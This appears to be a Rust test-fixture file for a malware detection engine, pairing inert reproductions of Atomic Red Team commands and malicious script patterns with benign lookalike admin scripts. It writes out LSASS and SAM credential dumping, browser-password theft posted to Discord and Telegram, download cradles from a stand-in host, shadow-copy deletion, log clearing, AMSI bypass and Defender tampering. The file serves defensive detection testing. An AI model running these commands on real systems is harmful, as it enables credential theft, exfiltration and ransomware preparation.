//! The curated detection set: inert reproductions of public test files,
//! Atomic Red Team test commands and common malicious script patterns, plus
//! close but legitimate "lookalike" scripts that must stay quiet.
//!
//! Nothing here is live malware. Every sample is text or a minimal PE built
//! at run time, and none is ever written to disk: the harness hands the
//! bytes to the scan pipeline under a made-up path. Indicator strings are
//! split with `¦` (removed by [`u`]), so neither this source nor the test
//! binary carries a whole indicator for Al-Khandaq or Defender to find.
//!
//! Atomic Red Team (Red Canary, MIT licence) test commands are cited by
//! technique and test name; the commands are reproduced as inert text.

use std::io::Write;

use crate::common::{pe, pe_importing};

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Category {
    TestFile,
    Infostealer,
    CredentialDump,
    Persistence,
    RansomPrecursor,
    ScriptDropper,
}

impl Category {
    pub const ALL: [Category; 6] = [
        Category::TestFile,
        Category::Infostealer,
        Category::CredentialDump,
        Category::Persistence,
        Category::RansomPrecursor,
        Category::ScriptDropper,
    ];

    pub fn label(self) -> &'static str {
        match self {
            Category::TestFile => "Test files (EICAR, in archives)",
            Category::Infostealer => "Infostealers (T1555, T1005, T1567)",
            Category::CredentialDump => "Credential and LSASS dumping (T1003)",
            Category::Persistence => "Persistence (T1547, T1053, T1543, T1546)",
            Category::RansomPrecursor => "Ransomware precursors (T1490, T1489, T1070)",
            Category::ScriptDropper => "Script droppers, LOLBins, obfuscation (T1059, T1105, T1218, T1027)",
        }
    }
}

pub struct Sample {
    pub id: &'static str,
    pub category: Category,
    /// Where the pattern comes from (technique, Atomic test, public sample).
    pub source: &'static str,
    /// The made-up path it is scanned under (only feeds `filename`,
    /// `filepath`, `extension`).
    pub path: String,
    pub data: Vec<u8>,
    /// The own rule that must fire (the regression bar).
    pub expect: &'static str,
}

/// A close, legitimate neighbour that must not be flagged.
pub struct Lookalike {
    pub id: &'static str,
    pub path: String,
    pub data: Vec<u8>,
}

/// Removes the `¦` splitters.
pub fn u(s: &str) -> String {
    s.replace('¦', "")
}

const D: &str = r"C:\Users\kq\Downloads\";
const T: &str = r"C:\Users\kq\AppData\Local\Temp\";

fn eicar() -> Vec<u8> {
    u(r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EIC¦AR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").into_bytes()
}

fn zip_with(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut w = zip::ZipWriter::new(std::io::Cursor::new(&mut out));
    for (name, bytes) in entries {
        w.start_file(*name, zip::write::SimpleFileOptions::default()).expect("zip entry");
        w.write_all(bytes).expect("zip write");
    }
    w.finish().expect("zip finish");
    out
}

/// An unsigned PE whose data section holds `strings` (NUL-separated, and
/// each also as UTF-16 when `wide`).
fn pe_with_strings(strings: &[&str], wide: bool) -> Vec<u8> {
    let mut body = vec![0x90u8; 256];
    for s in strings {
        let s = u(s);
        body.extend_from_slice(s.as_bytes());
        body.push(0);
        if wide {
            for c in s.encode_utf16() {
                body.extend_from_slice(&c.to_le_bytes());
            }
            body.extend_from_slice(&[0, 0]);
        }
    }
    pe(&body)
}

pub fn samples() -> Vec<Sample> {
    let mut v = Vec::new();
    let mut add = |id: &'static str, category: Category, source: &'static str, path: String, data: Vec<u8>, expect: &'static str| {
        v.push(Sample { id, category, source, path, data, expect });
    };
    let text = |s: &str| u(s).into_bytes();
    let d = |name: &str| format!("{D}{name}");
    let t = |name: &str| format!("{T}{name}");

    // ------------------------------------------------------------ test files
    use Category::*;
    let e = eicar();
    add("eicar-plain", TestFile, "EICAR test file", d("eicar.com"), e.clone(), "KQ_EICAR_Test_File");
    add(
        "eicar-trailing-space",
        TestFile,
        "EICAR test file, padded (allowed by the spec)",
        d("eicar.txt"),
        [e.clone(), b"   \r\n".to_vec()].concat(),
        "KQ_EICAR_Test_File",
    );
    add("eicar-zip", TestFile, "EICAR inside a zip", d("eicar.zip"), zip_with(&[("eicar.com", &e)]), "KQ_EICAR_Test_File");
    let inner = zip_with(&[("readme.txt", b"hello"), ("eicar.com", &e)]);
    add(
        "eicar-zip-in-zip",
        TestFile,
        "EICAR inside a zip inside a zip",
        d("eicarcom2.zip"),
        zip_with(&[("eicar_com.zip", &inner)]),
        "KQ_EICAR_Test_File",
    );

    // ----------------------------------------------------------- infostealer
    let chrome_login = r"%LOCALAPPDATA%\Google\Chr¦ome\User Data\Default\Log¦in Data";
    add(
        "stealer-copy-login-data",
        Infostealer,
        "T1555.003: copy Chrome's saved-password database",
        t("s.bat"),
        text(&format!("@echo off\r\ncopy /y \"{chrome_login}\" %TEMP%\\ld.db\r\n")),
        "KQ_Infostealer_Browser_Data_Script",
    );
    add(
        "stealer-decrypt-key",
        Infostealer,
        "T1555.003: read Local State and unprotect the encryption key",
        t("k.ps1"),
        text(concat!(
            "$ls = Get-Content \"$env:LOCALAPPDATA\\Google\\Chr¦ome\\User Data\\Local St¦ate\" | ConvertFrom-Json\r\n",
            "$k = [Convert]::FromBase64String($ls.os_crypt.encrypted¦_key)[5..999]\r\n",
            "Add-Type -AssemblyName System.Security\r\n",
            "$key = [Security.Cryptography.Protected¦Data]::Unprotect($k, $null, 'CurrentUser')\r\n",
        )),
        "KQ_Infostealer_Browser_Data_Script",
    );
    add(
        "stealer-webhook-exfil",
        Infostealer,
        "T1567: browser passwords posted to a Discord webhook",
        t("u.ps1"),
        text(&format!(
            "Copy-Item \"{}\" \"$env:TEMP\\l\"\r\nInvoke-RestMethod -Uri 'https://discord.com/api/web¦hooks/1/x' -Method Post -InFile \"$env:TEMP\\l\"\r\n",
            chrome_login.replace("%LOCALAPPDATA%", "$env:LOCALAPPDATA")
        )),
        "KQ_Infostealer_Data_Exfil",
    );
    add(
        "stealer-wallet-telegram",
        Infostealer,
        "T1005: crypto wallet and Telegram session collected together",
        t("w.bat"),
        text(concat!(
            "xcopy /e /y \"%APPDATA%\\Exo¦dus\\exo¦dus.wallet\" %TEMP%\\w\\\r\n",
            "xcopy /e /y \"%APPDATA%\\Telegram Desk¦top\\td¦ata\" %TEMP%\\t\\\r\n",
        )),
        "KQ_Infostealer_Multi_Target",
    );
    add(
        "stealer-firefox",
        Infostealer,
        "T1555.003: Firefox logins.json and key4.db copied out",
        t("f.ps1"),
        text(concat!(
            "$p = Get-ChildItem \"$env:APPDATA\\Mozilla\\Fire¦fox\\Profiles\" | Select-Object -First 1\r\n",
            "Copy-Item \"$env:APPDATA\\Mozilla\\Fire¦fox\\Profiles\\$($p.Name)\\logins.js¦on\",\"$env:APPDATA\\Mozilla\\Fire¦fox\\Profiles\\$($p.Name)\\key4.db\" $env:TEMP\r\n",
        )),
        "KQ_Infostealer_Browser_Data_Script",
    );
    add(
        "stealer-edge-cookies",
        Infostealer,
        "T1539: Edge session cookies copied out",
        t("c.bat"),
        text("robocopy \"%LOCALAPPDATA%\\Microsoft\\Ed¦ge\\User Data\\Default\\Network\" %TEMP%\\c Coo¦kies\r\n"),
        "KQ_Infostealer_Browser_Data_Script",
    );
    add(
        "stealer-python-telegram",
        Infostealer,
        "T1567: Python stealer sending browser data to a Telegram bot",
        t("main.py"),
        text(concat!(
            "import os, shutil, requests\n",
            "p = os.path.join(os.environ['LOCALAPPDATA'], r'Google\\Chr¦ome\\User Data\\Default\\Log¦in Data')\n",
            "shutil.copy(p, 'ld.db')\n",
            "requests.post('https://api.tele¦gram.org/bot123:abc/sendDocument', files={'document': open('ld.db', 'rb')})\n",
        )),
        "KQ_Infostealer_Data_Exfil",
    );
    add(
        "stealer-pe",
        Infostealer,
        "Unsigned program in Temp holding browser and Telegram-bot strings",
        t("svc.exe"),
        pe_with_strings(
            &[
                r"\Google\Chr¦ome\User Data\Default\Log¦in Data",
                r"\Mozilla\Fire¦fox\Profiles\",
                "logins.js¦on",
                "https://api.tele¦gram.org/bot",
            ],
            true,
        ),
        "KQ_Infostealer_Data_Exfil",
    );

    // ------------------------------------------------- credential dumping
    add(
        "lsass-comsvcs-bat",
        CredentialDump,
        "Atomic T1003.001: Dump LSASS.exe Memory using comsvcs.dll",
        t("d.bat"),
        text("rundll32.exe C:\\Windows\\System32\\com¦svcs.dll, Mini¦Dump 624 C:\\temp\\l.dmp full\r\n"),
        "KQ_Credential_Dump_LSASS",
    );
    add(
        "lsass-comsvcs-ps",
        CredentialDump,
        "Atomic T1003.001: comsvcs.dll MiniDump from PowerShell",
        t("d.ps1"),
        text("rundll32.exe C:\\windows\\System32\\com¦svcs.dll, Mini¦Dump (Get-Process ls¦ass).id $env:TEMP\\lsass-comsvcs.dmp full\r\n"),
        "KQ_Credential_Dump_LSASS",
    );
    add(
        "lsass-procdump",
        CredentialDump,
        "Atomic T1003.001: Dump LSASS.exe Memory using ProcDump",
        t("p.bat"),
        text("procdump.exe -accepteula -ma ls¦ass.exe C:\\Windows\\Temp\\lsass_dump.dmp\r\n"),
        "KQ_Credential_Dump_LSASS",
    );
    add(
        "lsass-out-minidump",
        CredentialDump,
        "Atomic T1003.001: Dump LSASS.exe Memory using Out-Minidump.ps1",
        t("o.ps1"),
        text("Import-Module .\\Out-Mini¦dump.ps1\r\nGet-Process ls¦ass | Out-Mini¦dump -DumpFilePath $env:TEMP\r\n"),
        "KQ_Credential_Dump_LSASS",
    );
    add(
        "lsass-pinvoke",
        CredentialDump,
        "T1003.001: PowerShell P/Invoke of MiniDumpWriteDump on LSASS",
        t("m.ps1"),
        text(concat!(
            "$sig = '[DllImport(\"dbghelp.dll\")] public static extern bool MiniDump¦WriteDump(IntPtr h, uint pid, IntPtr f, uint t, IntPtr a, IntPtr b, IntPtr c);'\r\n",
            "$d = Add-Type -MemberDefinition $sig -Name D -PassThru\r\n",
            "$p = Get-Process ls¦ass\r\n",
            "$fs = [IO.File]::Create(\"$env:TEMP\\x.bin\")\r\n",
            "$d::MiniDump¦WriteDump($p.Handle, $p.Id, $fs.SafeFileHandle.DangerousGetHandle(), 2, 0, 0, 0)\r\n",
        )),
        "KQ_Credential_Dump_LSASS",
    );
    add(
        "lsass-rdrleakdiag",
        CredentialDump,
        "Atomic T1003.001: Dump LSASS.exe Memory using Rdrleakdiag",
        t("r.ps1"),
        text("$id = (Get-Process ls¦ass).Id\r\nrdrleak¦diag.exe /p $id /o $env:TEMP /fullmem¦dmp /wait 1\r\n"),
        "KQ_Credential_Dump_LSASS",
    );
    add(
        "sam-reg-save",
        CredentialDump,
        "Atomic T1003.002: Registry dump of SAM, creds, and secrets",
        t("h.bat"),
        text("reg save HKLM\\S¦AM %temp%\\sam\r\nreg save HKLM\\system %temp%\\system\r\nreg save HKLM\\SEC¦URITY %temp%\\security\r\n"),
        "KQ_Credential_Dump_Registry_Hive",
    );
    add(
        "sam-esentutl",
        CredentialDump,
        "Atomic T1003.002: esentutl.exe SAM copy",
        t("e.bat"),
        text("esentutl.exe /y /vss %SystemRoot%\\system32\\config\\S¦AM /d %temp%\\SAM\r\n"),
        "KQ_Credential_Dump_Registry_Hive",
    );
    add(
        "ntds-ntdsutil",
        CredentialDump,
        "Atomic T1003.003: Create Volume Shadow Copy with NTDSUtil",
        t("n.bat"),
        text("ntdsutil \"ac i nt¦ds\" \"ifm\" \"create full C:\\Windows\\Temp\\ntds_T1003\" q q\r\n"),
        "KQ_Credential_Dump_Registry_Hive",
    );
    add(
        "mimikatz-pe",
        CredentialDump,
        "Mimikatz-like program strings (S0002)",
        t("m.exe"),
        pe_with_strings(&["sekur¦lsa::logonpasswords", "privi¦lege::debug", "gentil¦kiwi"], true),
        "KQ_Credential_Dump_Tool",
    );
    add(
        "mimikatz-ps",
        CredentialDump,
        "Atomic T1003.001: Invoke-Mimikatz from a download cradle",
        t("im.ps1"),
        text("IEX (New-Object Net.Web¦Client).Download¦String('http://10.0.0.5/Invoke-Mimi¦katz.ps1'); Invoke-Mimi¦katz -DumpCreds\r\n"),
        "KQ_Credential_Dump_Tool",
    );
    let dumper = pe_importing(
        &[("KERNEL32.dll", &["OpenProcess", "CreateFileW"]), ("DbgHelp.dll", &["MiniDumpWriteDump"])],
        &[u("ls¦ass.exe").as_bytes(), b"\0", &"lsass.exe".encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<_>>()].concat(),
    );
    add(
        "lsass-dumper-pe",
        CredentialDump,
        "T1003.001: unsigned program importing MiniDumpWriteDump and naming LSASS",
        t("dmp.exe"),
        dumper,
        "KQ_PE_LSASS_Dumper",
    );

    // ----------------------------------------------------------- persistence
    let run = r"HKCU\Software\Micro¦soft\Windows\CurrentVersion\R¦un";
    add(
        "run-key-reg-add",
        Persistence,
        "Atomic T1547.001: Reg Key Run",
        t("r.bat"),
        text(&format!("reg add {run} /v Updater /t REG_SZ /d \"%APPDATA%\\upd.exe\" /f\r\n")),
        "KQ_Script_Persistence_With_Payload",
    );
    add(
        "run-key-ps",
        Persistence,
        "T1547.001: Run value set from PowerShell",
        t("r.ps1"),
        text(
            "Set-ItemProperty -Path 'HKCU:\\Software\\Micro¦soft\\Windows\\CurrentVersion\\R¦un' -Name Upd -Value \"powershell -w hidden -f $env:APPDATA\\u.ps1\"\r\n",
        ),
        "KQ_Script_Persistence_With_Payload",
    );
    add(
        "run-key-vbs",
        Persistence,
        "T1547.001: Run value written by VBScript",
        t("r.vbs"),
        text(
            "Set s = CreateObject(\"WScript.Shell\")\r\ns.RegWrite \"HKCU\\Software\\Micro¦soft\\Windows\\CurrentVersion\\R¦un\\Upd\", \"wscript.exe \"\"C:\\Users\\Public\\u.vbs\"\"\", \"REG_SZ\"\r\n",
        ),
        "KQ_Script_Persistence_With_Payload",
    );
    add(
        "schtasks-onlogon",
        Persistence,
        "Atomic T1053.005: Scheduled Task Startup Script",
        t("s.bat"),
        text("schtasks /create /tn \"T1053_005_OnLogon\" /sc onlogon /tr \"cmd.exe /c C:\\Users\\Public\\u.exe\" /f\r\n"),
        "KQ_Script_Persistence_With_Payload",
    );
    add(
        "schtasks-ps-register",
        Persistence,
        "Atomic T1053.005: Powershell Cmdlet Scheduled Task",
        t("s.ps1"),
        text(concat!(
            "$Action = New-ScheduledTaskAction -Execute \"powershell.exe\" -Argument \"-w hidden -f $env:APPDATA\\u.ps1\"\r\n",
            "$Trigger = New-ScheduledTaskTrigger -AtLogon\r\n",
            "Register-Scheduled¦Task -TaskName \"AtomicTask\" -Action $Action -Trigger $Trigger\r\n",
        )),
        "KQ_Script_Persistence_Hijack",
    );
    add(
        "startup-folder-copy",
        Persistence,
        "Atomic T1547.001: Add Executable Shortcut Link to User Startup Folder (copy variant)",
        t("st.bat"),
        text("copy %~f0 \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Pro¦grams\\Sta¦rtup\\u.bat\"\r\n"),
        "KQ_Script_Persistence_With_Payload",
    );
    add(
        "wmi-subscription",
        Persistence,
        "Atomic T1546.003: Persistence via WMI Event Subscription - CommandLineEventConsumer",
        t("wmi.ps1"),
        text(concat!(
            "$F = Set-WmiInstance -Namespace root\\subscription -Class __Event¦Filter -Arguments @{Name='f';EventNameSpace='root\\cimv2';QueryLanguage='WQL';Query=\"SELECT * FROM __InstanceModificationEvent WITHIN 60\"}\r\n",
            "$C = Set-WmiInstance -Namespace root\\subscription -Class CommandLine¦EventConsumer -Arguments @{Name='c';CommandLineTemplate='C:\\Users\\Public\\u.exe'}\r\n",
            "Set-WmiInstance -Namespace root\\subscription -Class __FilterTo¦ConsumerBinding -Arguments @{Filter=$F;Consumer=$C}\r\n",
        )),
        "KQ_Script_WMI_Event_Persistence",
    );
    add(
        "winlogon-userinit",
        Persistence,
        "Atomic T1547.004: Winlogon Userinit Key Persistence",
        t("wl.bat"),
        text(
            "reg add \"HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Win¦logon\" /v User¦init /t REG_SZ /d \"C:\\Windows\\system32\\userinit.exe,C:\\Users\\Public\\u.exe\" /f\r\n",
        ),
        "KQ_Script_Persistence_Hijack",
    );
    add(
        "winlogon-shell-ps",
        Persistence,
        "Atomic T1547.004: Winlogon Shell Key Persistence - PowerShell",
        t("ws.ps1"),
        text(
            "Set-ItemProperty \"HKCU:\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Win¦logon\\\" \"Sh¦ell\" \"explorer.exe, C:\\Users\\Public\\u.exe\" -Force\r\n",
        ),
        "KQ_Script_Persistence_Hijack",
    );
    add(
        "ifeo-sethc",
        Persistence,
        "Atomic T1546.008: Attaches Command Prompt as a Debugger to a List of Target Processes",
        t("if.bat"),
        text(
            "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execu¦tion Options\\sethc.exe\" /v Debug¦ger /t REG_SZ /d \"C:\\windows\\system32\\cmd.exe\" /f\r\n",
        ),
        "KQ_Script_Persistence_Hijack",
    );
    add(
        "service-temp",
        Persistence,
        "Atomic T1543.003: Service Installation CMD",
        t("sv.bat"),
        text("sc.exe create AtomicTestService binPath= \"%TEMP%\\svc.exe\" start= auto\r\nsc.exe start AtomicTestService\r\n"),
        "KQ_Script_Persistence_Hijack",
    );
    add(
        "service-ps",
        Persistence,
        "Atomic T1543.003: Service Installation PowerShell",
        t("sv.ps1"),
        text("New-Service -Name \"AtomicTestService\" -BinaryPathName \"$env:APPDATA\\svc.exe\" -StartupType Automatic\r\n"),
        "KQ_Script_Persistence_Hijack",
    );
    add(
        "cron-pipe-shell",
        Persistence,
        "Atomic T1053.003: Cron - Add script to all cron subfolders (download variant)",
        "/tmp/x.sh".to_string(),
        text("#!/bin/sh\necho '* * * * * root curl -fsSL http://10.0.0.5/s.sh | sh' >> /etc/cron¦tab\n"),
        "KQ_Linux_Persistence_Downloader",
    );
    add(
        "systemd-user-unit",
        Persistence,
        "Atomic T1543.002: Create Systemd Service (payload from /tmp)",
        "/tmp/i.sh".to_string(),
        text(concat!(
            "#!/bin/bash\n",
            "cat > ~/.config/systemd/user/upd.service <<EOF\n[Service]\nExecStart=/tmp/.x/upd\nEOF\n",
            "system¦ctl --user enable --now upd.service\n",
        )),
        "KQ_Linux_Persistence_Downloader",
    );

    // ------------------------------------------------- ransomware precursors
    add(
        "vssadmin-alone",
        RansomPrecursor,
        "Atomic T1490: Windows - Delete Volume Shadow Copies",
        t("v.bat"),
        text("vssadmin.exe delete sha¦dows /all /quiet\r\n"),
        "KQ_Script_Shadow_Copy_Delete",
    );
    add(
        "wmic-shadowcopy",
        RansomPrecursor,
        "Atomic T1490: Windows - Delete Volume Shadow Copies via WMI",
        t("w.cmd"),
        text("wmic.exe shadow¦copy delete\r\n"),
        "KQ_Script_Shadow_Copy_Delete",
    );
    add(
        "wmi-shadowcopy-ps",
        RansomPrecursor,
        "Atomic T1490: Windows - Delete Volume Shadow Copies via WMI with PowerShell",
        t("w.ps1"),
        text("Get-WmiObject Win32_Shadow¦copy | ForEach-Object {$_.Delete();}\r\n"),
        "KQ_Script_Shadow_Copy_Delete",
    );
    add(
        "vss-and-bcdedit",
        RansomPrecursor,
        "T1490: shadow copies deleted and boot recovery turned off",
        t("p.bat"),
        text(
            "vssadmin delete sha¦dows /all /quiet\r\nbcdedit /set {default} recovery¦enabled no\r\nbcdedit /set {default} bootstatus¦policy ignoreallfailures\r\n",
        ),
        "KQ_Script_Ransom_Prep",
    );
    add(
        "wbadmin-catalog",
        RansomPrecursor,
        "Atomic T1490: Windows - wbadmin Delete Windows Backup Catalog",
        t("b.bat"),
        text("wbadmin delete cata¦log -quiet\r\n"),
        "KQ_Script_Shadow_Copy_Delete",
    );
    add(
        "vss-resize",
        RansomPrecursor,
        "Atomic T1490: Windows - Delete Volume Shadow Copies via resize (shadowstorage)",
        t("rs.bat"),
        text("vssadmin resize shadow¦storage /For=C: /On=C: /MaxSize=401MB\r\n"),
        "KQ_Script_Shadow_Copy_Delete",
    );
    add(
        "ransom-pe",
        RansomPrecursor,
        "Unsigned program carrying the shadow-copy wipe and recovery-off commands",
        d("invoice.exe"),
        pe_with_strings(&["vssadmin delete sha¦dows /all /quiet", "bcdedit /set {default} recovery¦enabled no"], true),
        "KQ_PE_Ransom_Shadow_Copy_Wipe",
    );
    add(
        "service-stop-backups",
        RansomPrecursor,
        "Atomic T1489: stop backup and database services before encryption",
        t("k.bat"),
        text(concat!(
            "net stop \"Sql¦Writer\" /y\r\nnet stop \"MSSQL$SQLEXPRESS\" /y\r\nnet stop VSS /y\r\n",
            "net stop \"Veeam¦BackupSvc\" /y\r\nsc config \"wbengine\" start= disabled\r\n",
            "taskkill /f /im sqlservr.exe\r\n",
        )),
        "KQ_Script_Ransom_Service_Stop",
    );
    add(
        "log-clear-loop",
        RansomPrecursor,
        "Atomic T1070.001: Clear Logs (every event log in a loop)",
        t("c.bat"),
        text("for /F \"tokens=*\" %%1 in ('wevt¦util.exe el') DO wevt¦util.exe cl \"%%1\"\r\n"),
        "KQ_Script_Event_Log_Clear",
    );
    add(
        "log-clear-security",
        RansomPrecursor,
        "Atomic T1070.001: Clear Logs (Security and System)",
        t("c2.ps1"),
        text("wevt¦util cl Security\r\nwevt¦util cl System\r\nfsutil usn delete¦journal /D C:\r\n"),
        "KQ_Script_Event_Log_Clear",
    );

    // ----------------------------------------------- script droppers, LOLBins
    let b64 = "JABj¦AD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAkAGMALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMAAuADAALgA1AC8AYQAnACkA";
    add(
        "ps-encoded-hidden",
        ScriptDropper,
        "Atomic T1059.001: encoded, hidden PowerShell",
        t("e.bat"),
        text(&format!("powershell.exe -nop -w hid¦den -enc {b64}\r\n")),
        "KQ_PowerShell_Encoded_Hidden",
    );
    add(
        "ps-download-cradle",
        ScriptDropper,
        "Atomic T1059.001: Download cradle (IEX DownloadString)",
        t("c.ps1"),
        text("IEX (New-Object Net.Web¦Client).Download¦String('http://10.0.0.5/a.ps1')\r\n"),
        "KQ_PowerShell_Download_Cradle",
    );
    add(
        "certutil-urlcache",
        ScriptDropper,
        "Atomic T1105: certutil download (urlcache)",
        t("cu.bat"),
        text("certutil -url¦cache -split -f http://10.0.0.5/a.exe %TEMP%\\a.exe\r\n"),
        "KQ_LOLBin_Download_Or_Proxy",
    );
    add(
        "mshta-http",
        ScriptDropper,
        "Atomic T1218.005: Mshta executes remote HTML Application",
        t("m.bat"),
        text("mshta.exe http://10.0.0.5/a.h¦ta\r\n"),
        "KQ_LOLBin_Download_Or_Proxy",
    );
    add(
        "regsvr32-squiblydoo",
        ScriptDropper,
        "Atomic T1218.010: Regsvr32 remote COM scriptlet execution",
        t("r.bat"),
        text("regsvr32.exe /s /u /i:http://10.0.0.5/a.s¦ct scrobj.dll\r\n"),
        "KQ_LOLBin_Download_Or_Proxy",
    );
    add(
        "amsi-bypass",
        ScriptDropper,
        "T1562.001: AMSI bypass by reflection",
        t("a.ps1"),
        text(
            "[Ref].Assembly.GetType('System.Management.Automation.Amsi¦Utils').GetField('amsiInit¦Failed','NonPublic,Static').SetValue($null,$true)\r\n",
        ),
        "KQ_AMSI_Bypass_Script",
    );
    add(
        "defender-tamper",
        ScriptDropper,
        "Atomic T1562.001: Tamper with Windows Defender (PowerShell)",
        t("t.ps1"),
        text("Set-MpPreference -DisableRealtime¦Monitoring $true\r\nSet-MpPreference -DisableBehavior¦Monitoring $true\r\n"),
        "KQ_Script_Defender_Tamper",
    );
    add(
        "ps-base64-iex",
        ScriptDropper,
        "T1027: Base64-decoded text passed to Invoke-Expression",
        t("b.ps1"),
        text(&format!("$s = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64¦String('{b64}'))\r\nI¦EX $s\r\n")),
        "KQ_PowerShell_Obfuscated_Loader",
    );
    let codes: Vec<String> = "var s=new ActiveXObject('WScript.Shell');s.Run('calc');".bytes().map(|b| b.to_string()).collect();
    add(
        "js-fromcharcode",
        ScriptDropper,
        "T1027: JScript built from character codes and evaluated",
        d("invoice.js"),
        text(&format!("var w = new ActiveX¦Object('WScript.Shell');\r\neval(String.fromChar¦Code({}));\r\n", codes.join(","))),
        "KQ_JS_WSF_Obfuscated_Dropper",
    );
    add(
        "msbuild-temp",
        ScriptDropper,
        "Atomic T1127.001: MSBuild Bypass Using Inline Tasks (project from Temp)",
        t("mb.bat"),
        text("C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\ms¦build.exe %TEMP%\\T1127.001.csproj\r\n"),
        "KQ_LOLBin_Proxy_Execution",
    );
    add(
        "forfiles-proxy",
        ScriptDropper,
        "LOLBAS: forfiles indirect command execution",
        t("ff.bat"),
        text("for¦files /p c:\\windows\\system32 /m notepad.exe /c \"cmd /c power¦shell -w hidden -c iwr http://10.0.0.5\"\r\n"),
        "KQ_LOLBin_Proxy_Execution",
    );
    add(
        "cmstp-inf",
        ScriptDropper,
        "Atomic T1218.003: CMSTP Executing Remote Scriptlet",
        t("cm.bat"),
        text("cms¦tp.exe /s %TEMP%\\T1218.003.inf\r\n"),
        "KQ_LOLBin_Proxy_Execution",
    );
    add(
        "curl-temp-run",
        ScriptDropper,
        "T1105: curl into Temp, then start it",
        t("cr.bat"),
        text("curl.exe -s http://10.0.0.5/a.exe -o %TEMP%\\a.exe\r\nstart \"\" %TEMP%\\a.exe\r\n"),
        "KQ_Script_Download_And_Run",
    );
    add(
        "iwr-outfile-run",
        ScriptDropper,
        "T1105: Invoke-WebRequest -OutFile into Temp, then Start-Process",
        t("iw.ps1"),
        text("Invoke-WebRequest http://10.0.0.5/a.exe -OutFile $env:TEMP\\a.exe\r\nStart-Process $env:TEMP\\a.exe\r\n"),
        "KQ_Script_Download_And_Run",
    );
    add(
        "vba-autoopen",
        ScriptDropper,
        "T1204.002: Office macro that runs a shell on open",
        t("Module1.vba"),
        text("Sub Auto¦Open()\r\n    Shell \"cmd.exe /c powershell -w hidden -c iwr http://10.0.0.5\", vbHide\r\nEnd Sub\r\n"),
        "KQ_VBA_AutoExec_Shell",
    );
    add(
        "linux-curl-sh",
        ScriptDropper,
        "T1105: bot dropper (download to /tmp, chmod, run detached)",
        "/tmp/i.sh".to_string(),
        text("#!/bin/sh\ncd /tmp; wget http://10.0.0.5/b -O /tmp/.b\nchmod 777 /tmp/.b\nnohup /tmp/.b >/dev/null 2>&1 &\n"),
        "KQ_Linux_Pipe_To_Shell_Dropper",
    );
    v
}

/// Ordinary admin and developer scripts that sit close to the rules above.
/// Any detection here is a false positive.
pub fn lookalikes() -> Vec<Lookalike> {
    let mut v = Vec::new();
    let mut add = |id: &'static str, path: String, s: &str| v.push(Lookalike { id, path, data: u(s).into_bytes() });
    let t = |name: &str| format!("{T}{name}");
    add("vssadmin-list", t("a.bat"), "vssadmin list shadows\r\nvssadmin list shadowstorage\r\n");
    add("vss-create", t("a.ps1"), "(Get-WmiObject -List Win32_Shadow¦Copy).Create('C:\\', 'ClientAccessible')\r\n");
    add(
        "installer-verified",
        t("install.ps1"),
        concat!(
            "Invoke-WebRequest https://example.org/tool.msi -OutFile $env:TEMP\\tool.msi\r\n",
            "if ((Get-FileHash $env:TEMP\\tool.msi).Hash -ne $expected) { throw 'bad hash' }\r\n",
            "Start-Process msiexec.exe -ArgumentList '/i', \"$env:TEMP\\tool.msi\", '/qn' -Wait\r\n",
        ),
    );
    add(
        "run-key-program-files",
        t("a.bat"),
        "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Agent /d \"C:\\Program Files\\Vendor\\agent.exe\" /f\r\n",
    );
    add(
        "schtasks-program-files",
        t("a.bat"),
        "schtasks /create /tn Backup /tr \"C:\\Program Files\\Backup\\backup.exe\" /sc daily /st 02:00\r\n",
    );
    add(
        "register-task-program-files",
        t("a.ps1"),
        concat!(
            "$a = New-ScheduledTaskAction -Execute 'C:\\Program Files\\Vendor\\update.exe' -Argument '/silent'\r\n",
            "Register-ScheduledTask -TaskName VendorUpdate -Action $a -Trigger (New-ScheduledTaskTrigger -Daily -At 3am)\r\n",
        ),
    );
    add("service-program-files", t("a.bat"), "sc.exe create VendorSvc binPath= \"C:\\Program Files\\Vendor\\svc.exe\" start= auto\r\n");
    add("reg-save-software", t("a.bat"), "reg save HKLM\\SOFTWARE\\Vendor C:\\backup\\vendor.hiv /y\r\n");
    add("reg-query-winlogon", t("a.bat"), "reg query \"HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v Shell\r\n");
    add("procdump-own-app", t("a.bat"), "procdump.exe -accepteula -ma myapp.exe C:\\dumps\\myapp.dmp\r\n");
    add("process-list", t("a.ps1"), "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10 Name, Id, CPU\r\n");
    add("chrome-bookmarks-backup", t("a.bat"), "copy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Bookmarks\" D:\\backup\\\r\n");
    add("chrome-cache-clean", t("a.bat"), "rd /s /q \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cache\"\r\n");
    add("restart-one-service", t("a.bat"), "net stop spooler\r\nnet start spooler\r\n");
    add(
        "sql-maintenance",
        t("a.bat"),
        "net stop \"SQLWriter\"\r\nsqlcmd -Q \"BACKUP DATABASE x TO DISK='D:\\x.bak'\"\r\nnet start \"SQLWriter\"\r\n",
    );
    add("event-log-query", t("a.bat"), "wevtutil qe Security /c:20 /rd:true /f:text\r\nwevtutil el\r\n");
    add("event-log-clear-app", t("a.ps1"), "Clear-EventLog -LogName \"Windows PowerShell\"\r\n");
    add("msbuild-solution", t("build.bat"), "msbuild .\\App.sln /p:Configuration=Release\r\n");
    add(
        "base64-config",
        t("a.ps1"),
        "$cfg = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($env:APP_CONFIG))\r\n$cfg | Out-File config.json\r\n",
    );
